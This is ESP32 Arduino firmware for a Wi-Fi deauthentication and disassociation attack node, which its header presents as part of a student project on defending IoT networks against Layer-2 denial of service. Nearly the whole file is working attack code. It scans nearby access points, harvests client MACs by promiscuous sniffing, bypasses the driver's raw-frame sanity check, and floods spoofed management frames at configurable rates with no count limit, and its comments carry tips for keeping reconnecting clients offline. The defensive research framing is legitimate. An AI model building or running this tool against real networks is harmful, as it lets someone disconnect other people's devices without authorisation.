/*
 * ESP32 Layer-2 DoS / Deauthentication + Disassociation Attack Node
 * FYP: Defending Legacy IoT Networks Against Layer-2 Wireless DoS
 * Firmware v1.0
 * ===========================================================================
 * Commands:
 *   scan                              scan + freeze AP list
 *   clients <idx|BSSID> [secs]        sniff stations on target AP, freeze list
 *   frame <deauth|disassoc|both>      frame type for subsequent attacks
 *   attack <idx|BSSID|clientMAC> [pps] [reason] [count]
 *   deauth <target> [pps] [reason] [count]     (sets frame=deauth, then attacks)
 *   disassoc <target> [pps] [reason] [count]   (sets frame=disassoc, then attacks)
 *   stop | status | help
 *
 */

#include <Arduino.h>

#define FW_VERSION "1.0"

// frame_ctrl high nibble
#define SUBTYPE_DEAUTH    0xC0
#define SUBTYPE_DISASSOC  0xA0

// frame mode bitmask
#define FRAME_DEAUTH      0x01
#define FRAME_DISASSOC    0x02
#define FRAME_BOTH        0x03

#define LED_PIN 2
#define MAX_APS 40
#define MAX_CLIENTS 32
#define PPS_MAX 500
#define CH_LOCK_TRIES 5

typedef struct {
  uint8_t frame_ctrl[2];
  uint8_t duration[2];
  uint8_t dest[6];
  uint8_t src[6];
  uint8_t bssid[6];
  uint8_t seq_ctrl[2];
  uint8_t reason[2];
} __attribute__((packed)) mgmt_frame_t;

struct ap_entry_t { uint8_t bssid[6]; char ssid[33]; uint8_t ch; int rssi; };

struct client_entry_t { uint8_t mac[6]; uint8_t ap[6]; uint8_t ch; };

struct target_t { uint8_t bssid[6]; uint8_t client[6]; bool unicast; char ssid[33]; uint8_t ch; int rssi; };

#include <WiFi.h>
#include <esp_wifi.h>
#include <string.h>

extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) { return 0; }

mgmt_frame_t frame;
static const uint8_t BROADCAST[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

const char* AP_SSID = "ESP32-Deauther";
const char* AP_PASS = "esp32wroom32";

// ---------------------------------------------------------------------------
// Frozen scan cache - indices stay valid until the next explicit scan
// ---------------------------------------------------------------------------
ap_entry_t aps[MAX_APS];
int        apCount = 0;

client_entry_t clients[MAX_CLIENTS];
volatile int   clientCount = 0;

// ---------------------------------------------------------------------------
// Attack state
// ---------------------------------------------------------------------------
bool     attacking   = false;
bool     unicast     = false;
uint8_t  targetBssid[6];
uint8_t  targetClient[6];
char     targetSsid[33];
uint8_t  targetCh    = 1;
uint8_t  frameMode   = FRAME_DEAUTH;   // deauth is the default: strongest signal
uint16_t reasonCode  = 2;              // deauth code set
uint16_t seq         = 0;
uint32_t periodUs    = 50000;
uint32_t lastSendUs  = 0;
uint32_t burstLimit  = 0;
uint32_t sent        = 0;
uint32_t failed      = 0;
uint32_t totalSent   = 0;
uint32_t startedAt   = 0;

uint8_t  sniffBssid[6];

// ---------------------------------------------------------------------------
void printHelp() {
  Serial.println();
  Serial.println("Commands:");
  Serial.println("  scan                              scan + freeze AP list");
  Serial.println("  clients <idx|BSSID> [secs]        sniff stations, default 10 s");
  Serial.println("  frame <deauth|disassoc|both>      frame type for attacks");
  Serial.println("  attack <idx|BSSID|clientMAC> [pps] [reason] [count]");
  Serial.println("  deauth <target> [pps] [reason] [count]");
  Serial.println("  disassoc <target> [pps] [reason] [count]");
  Serial.println("  stop | status | help");
  Serial.println();
  Serial.println("deauth: breaks auth + association, works on state 2 and 3");
  Serial.println("disassoc: breaks association only, state 3 clients only");
  Serial.println("both: alternates subtypes per frame");
  Serial.println();
  Serial.printf("defaults: 20 pps, max %u pps, reason 2/8, count 0 = unlimited\n", PPS_MAX);
  Serial.println();
}

void printMac(const uint8_t* m) {
  Serial.printf("%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
}

bool parseMac(const char* s, uint8_t* out) {
  unsigned v[6];
  if (sscanf(s, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) return false;
  for (int i = 0; i < 6; i++) {
    if (v[i] > 0xFF) return false;
    out[i] = (uint8_t)v[i];
  }
  return true;
}

const char* modeName(uint8_t m) {
  if (m == FRAME_DEAUTH)   return "deauth";
  if (m == FRAME_DISASSOC) return "disassoc";
  return "deauth+disassoc";   // alternating
}

void lookupSsid(const uint8_t* bssid, char* out) {
  strcpy(out, "?");
  for (int i = 0; i < apCount; i++) {
    if (memcmp(aps[i].bssid, bssid, 6) == 0) {
      strncpy(out, aps[i].ssid, 32);
      out[32] = 0;
      return;
    }
  }
}

void fillAp(target_t* t, const ap_entry_t* a) {
  memcpy(t->bssid, a->bssid, 6);
  t->unicast = false;
  strncpy(t->ssid, a->ssid, 32);
  t->ssid[32] = 0;
  t->ch   = a->ch;
  t->rssi = a->rssi;
}

// ---------------------------------------------------------------------------
// Station harvesting
// ---------------------------------------------------------------------------
void addClient(const uint8_t* mac) {
  int n = clientCount;
  for (int i = 0; i < n; i++) if (memcmp(clients[i].mac, mac, 6) == 0) return;
  if (n >= MAX_CLIENTS) return;
  memcpy(clients[n].mac, mac, 6);
  memcpy(clients[n].ap, sniffBssid, 6);
  clients[n].ch = targetCh;
  clientCount = n + 1;
}

void IRAM_ATTR snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  const uint8_t* d = p->payload;
  if (p->rx_ctrl.sig_len < 24) return;

  const uint8_t* a1 = d + 4;
  const uint8_t* a2 = d + 10;
  const uint8_t* sta = NULL;

  if (memcmp(a1, sniffBssid, 6) == 0)      sta = a2;
  else if (memcmp(a2, sniffBssid, 6) == 0) sta = a1;
  else return;

  if (sta[0] & 0x01) return;                        // group address
  if (memcmp(sta, sniffBssid, 6) == 0) return;      // the AP itself
  addClient(sta);
}

/*
 * Harvest station MACs. Needed because broadcast frames are widely ignored and
 * unicast is the reliable form for either subtype. A station only appears here
 * if it transmits, so on an idle AP trigger some traffic or a reconnect.
 */
void doClients(target_t* t, uint32_t secs) {
  if (secs == 0) secs = 10;
  if (secs > 120) secs = 120;

  memcpy(sniffBssid, t->bssid, 6);
  targetCh = t->ch;
  clientCount = 0;

  Serial.print("Sniffing stations on '"); Serial.print(t->ssid);
  Serial.print("' ch "); Serial.print(t->ch);
  Serial.printf(" for %us ...\n", secs);

  if (!lockChannel()) return;

  wifi_promiscuous_filter_t filt;
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_promiscuous(true);

  uint32_t end = millis() + secs * 1000;
  while ((int32_t)(millis() - end) < 0) delay(20);

  esp_wifi_set_promiscuous(false);

  int n = clientCount;
  if (n == 0) { Serial.println("no stations seen (idle AP, wrong channel, or 5 GHz)"); return; }
  Serial.printf("%d station(s) - list frozen, use MAC with attack\n", n);
  for (int i = 0; i < n; i++) {
    Serial.printf("  [%d] ", i); printMac(clients[i].mac); Serial.println();
  }
}

// ---------------------------------------------------------------------------
bool lockChannel() {
  for (int i = 0; i < CH_LOCK_TRIES; i++) {
    esp_wifi_set_channel(targetCh, WIFI_SECOND_CHAN_NONE);
    delay(10);
    uint8_t now; wifi_second_chan_t sec;
    esp_wifi_get_channel(&now, &sec);
    if (now == targetCh) { Serial.printf("  radio locked on ch %u\n", now); return true; }
  }
  Serial.printf("  WARNING: radio stuck, wanted ch %u - aborting\n", targetCh);
  return false;
}

// ---------------------------------------------------------------------------
void doScan() {
  apCount = 0;
  clientCount = 0;

  int n = WiFi.scanNetworks(false, true);
  if (n <= 0) { Serial.println("scan failed / no networks"); return; }

  Serial.printf("%-4s %-26s %-18s %-4s %s\n", "IDX", "SSID", "BSSID", "CH", "RSSI");
  for (int i = 0; i < n && apCount < MAX_APS; i++) {
    ap_entry_t& a = aps[apCount];
    memcpy(a.bssid, WiFi.BSSID(i), 6);
    strncpy(a.ssid, WiFi.SSID(i).c_str(), sizeof(a.ssid) - 1);
    a.ssid[sizeof(a.ssid) - 1] = 0;
    a.ch   = WiFi.channel(i);
    a.rssi = WiFi.RSSI(i);

    Serial.printf("%-4d %-26s %-18s %-4u %d\n",
      apCount, a.ssid, WiFi.BSSIDstr(i).c_str(), a.ch, a.rssi);
    apCount++;
  }
  Serial.printf("%d networks - list frozen, indices valid until next scan\n", apCount);
}

// ---------------------------------------------------------------------------
void sendFrame() {
  if (unicast) memcpy(frame.dest, targetClient, 6);
  else         memcpy(frame.dest, BROADCAST, 6);

  memcpy(frame.src,   targetBssid, 6);
  memcpy(frame.bssid, targetBssid, 6);

  /*
   * Subtype selection. `both` alternates on the send counter so consecutive
   * frames differ; a detector with aliased counters will show one subtype
   * frozen and the other inflated, which is the failure the mode exists to
   * expose.
   */
  if (frameMode == FRAME_BOTH)
    frame.frame_ctrl[0] = (sent & 1) ? SUBTYPE_DISASSOC : SUBTYPE_DEAUTH;
  else
    frame.frame_ctrl[0] = (frameMode == FRAME_DISASSOC) ? SUBTYPE_DISASSOC : SUBTYPE_DEAUTH;

  // 12-bit sequence number in the high nibble, fragment number in the low.
  // Incrementing matters: some drivers drop repeats as duplicates.
  frame.seq_ctrl[0] = (uint8_t)((seq << 4) & 0xF0);
  frame.seq_ctrl[1] = (uint8_t)(seq >> 4);
  seq = (seq + 1) & 0x0FFF;

  frame.reason[0] = reasonCode & 0xFF;
  frame.reason[1] = (reasonCode >> 8) & 0xFF;

  if (esp_wifi_80211_tx(WIFI_IF_AP, &frame, sizeof(frame), false) == ESP_OK) {
    sent++;
    totalSent++;
  } else {
    failed++;
  }
}

bool resolveTarget(const String& arg, target_t* t) {
  memset(t, 0, sizeof(*t));

  if (arg.indexOf(':') >= 0) {
    uint8_t mac[6];
    if (!parseMac(arg.c_str(), mac)) { Serial.println("malformed MAC"); return false; }

    // A known station MAC wins: unicast is the reliable form.
    for (int i = 0; i < clientCount; i++) {
      if (memcmp(clients[i].mac, mac, 6) == 0) {
        memcpy(t->bssid, clients[i].ap, 6);
        memcpy(t->client, mac, 6);
        t->unicast = true;
        t->ch = clients[i].ch;
        lookupSsid(t->bssid, t->ssid);
        Serial.print("Unicast to station "); printMac(mac);
        Serial.print(" via '"); Serial.print(t->ssid); Serial.println("'");
        return true;
      }
    }

    for (int i = 0; i < apCount; i++) {
      if (memcmp(aps[i].bssid, mac, 6) == 0) { fillAp(t, &aps[i]); return true; }
    }

    Serial.print("Locating "); printMac(mac); Serial.println(" ...");
    int n = WiFi.scanNetworks(false, true);
    for (int i = 0; i < n; i++) {
      if (memcmp(WiFi.BSSID(i), mac, 6) == 0) {
        ap_entry_t tmp;
        memcpy(tmp.bssid, mac, 6);
        strncpy(tmp.ssid, WiFi.SSID(i).c_str(), 32);
        tmp.ssid[32] = 0;
        tmp.ch   = WiFi.channel(i);
        tmp.rssi = WiFi.RSSI(i);
        fillAp(t, &tmp);
        return true;
      }
    }
    Serial.println("MAC not found (out of range, 5 GHz, or not associated)");
    return false;
  }

  if (apCount == 0) { Serial.println("list empty - run 'scan' first"); return false; }
  int idx = arg.toInt();
  if (idx < 0 || idx >= apCount) { Serial.printf("bad index (0-%d)\n", apCount - 1); return false; }
  fillAp(t, &aps[idx]);
  return true;
}

void beginAttack(target_t* t, uint32_t pps, uint16_t reason, uint32_t count) {
  memcpy(targetBssid, t->bssid, 6);
  memcpy(targetClient, t->client, 6);
  unicast = t->unicast;
  strncpy(targetSsid, t->ssid, 32);
  targetSsid[32] = 0;
  targetCh   = t->ch;
  reasonCode = reason;
  burstLimit = count;

  Serial.print("Target: '"); Serial.print(targetSsid);
  Serial.print("'  BSSID "); printMac(targetBssid);
  Serial.printf("  ch %u  rssi %d  %s  pps %u  reason %u  count %u\n",
    targetCh, t->rssi, unicast ? "unicast" : "broadcast", pps, reason, count);

  if (!lockChannel()) { attacking = false; return; }

  periodUs   = 1000000UL / pps;
  sent = failed = 0;
  startedAt  = millis();
  lastSendUs = micros() - periodUs;
  attacking  = true;
  Serial.printf("Attacking with %s at ~%u pps. 'stop' to halt.\n", modeName(frameMode), pps);
}

void stopAttack() {
  if (!attacking) { Serial.println("not attacking"); return; }

  attacking = false;
  uint32_t ms = millis() - startedAt;
  if (ms == 0) ms = 1;

  Serial.printf("Stopped after %lums: %u sent, %u failed\n", ms, sent, failed);
  Serial.printf("effective rate ~%u pps, lifetime total %u\n", sent * 1000 / ms, totalSent);
  burstLimit = 0;
}

void cmdAttack(const String& args, uint8_t forcedMode) {
  String rest = args;
  rest.trim();
  if (rest.length() == 0) {
    Serial.println("usage: attack <idx|BSSID|clientMAC> [pps] [reason] [count]");
    return;
  }

  String tok[4];
  int nt = 0, start = 0;
  while (nt < 4 && start <= (int)rest.length()) {
    int sp = rest.indexOf(' ', start);
    if (sp < 0) sp = rest.length();
    tok[nt++] = rest.substring(start, sp);
    start = sp + 1;
  }

  uint32_t pps    = (nt > 1) ? tok[1].toInt() : 20;
  uint16_t reason = (nt > 2) ? (uint16_t)tok[2].toInt() : 0;
  uint32_t count  = (nt > 3) ? tok[3].toInt() : 0;

  if (forcedMode) frameMode = forcedMode;
  if (pps == 0) pps = 20;
  if (pps > PPS_MAX) pps = PPS_MAX;

  /*
   * Reason default follows the subtype: 2 ("previous authentication no longer
   * valid") for deauth, 8 ("sending STA is leaving BSS") for disassoc. Reason 7
   * ("class 3 frame from nonassociated STA") is worth trying on clients that
   * re-associate too fast for a reason-2 flood to keep down.
   */
  if (reason == 0) reason = (frameMode == FRAME_DISASSOC) ? 8 : 2;

  target_t t;
  if (!resolveTarget(tok[0], &t)) return;
  beginAttack(&t, pps, reason, count);
}

// ---------------------------------------------------------------------------
void setup() {
  Serial.begin(115200);
  Serial.setTimeout(50);
  delay(500);

  memset(&frame, 0, sizeof(frame));
  frame.duration[0] = 0x00; frame.duration[1] = 0x00;

  if (LED_PIN >= 0) { pinMode(LED_PIN, OUTPUT); digitalWrite(LED_PIN, LOW); }

  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS, 1);
  WiFi.setSleep(false);

  Serial.printf("\nESP32 attack node v%s ready. frame len = %u bytes\n",
    FW_VERSION, (unsigned)sizeof(frame));
  printHelp();
}

void loop() {
  if (Serial.available()) {
    String cmd = Serial.readStringUntil('\n');
    cmd.trim();

    if (cmd == "scan") { doScan(); if (attacking) lockChannel(); }
    else if (cmd == "stop") { stopAttack(); }
    else if (cmd == "help") { printHelp(); }
    else if (cmd == "status") {
      Serial.printf("attacking=%s  frame=%s  target='%s'  %s  ch=%u  period=%luus  sent=%u  failed=%u  total=%u\n",
        attacking ? "yes" : "no", modeName(frameMode), targetSsid,
        unicast ? "unicast" : "broadcast", targetCh, (unsigned long)periodUs, sent, failed, totalSent);
    }
    else if (cmd.startsWith("frame ")) {
      String m = cmd.substring(6); m.trim();
      if (m == "deauth")        { frameMode = FRAME_DEAUTH;   Serial.println("frame = deauth"); }
      else if (m == "disassoc") { frameMode = FRAME_DISASSOC; Serial.println("frame = disassoc"); }
      else if (m == "both")     { frameMode = FRAME_BOTH;     Serial.println("frame = deauth+disassoc"); }
      else Serial.println("usage: frame <deauth|disassoc|both>");
    }
    else if (cmd.startsWith("clients")) {
      String a = cmd.substring(7); a.trim();
      uint32_t secs = 10;
      int sp = a.indexOf(' ');
      if (sp > 0) { secs = a.substring(sp + 1).toInt(); a = a.substring(0, sp); }
      target_t t;
      if (a.length() && resolveTarget(a, &t)) doClients(&t, secs);
      else if (!a.length()) Serial.println("usage: clients <idx|BSSID> [secs]");
    }
    else if (cmd.startsWith("attack"))   { cmdAttack(cmd.substring(6), 0); }
    else if (cmd.startsWith("deauth"))   { cmdAttack(cmd.substring(6), FRAME_DEAUTH); }
    else if (cmd.startsWith("disassoc")) { cmdAttack(cmd.substring(9), FRAME_DISASSOC); }
    else Serial.println("unknown command (try 'help')");
  }

  if (attacking) {
    if (burstLimit && (sent + failed) >= burstLimit) {
      stopAttack();
    } else {
      uint32_t now = micros();
      if ((uint32_t)(now - lastSendUs) >= periodUs) {
        lastSendUs = now;
        sendFrame();
      }
    }
  }

  if (LED_PIN >= 0) digitalWrite(LED_PIN, attacking ? HIGH : LOW);
}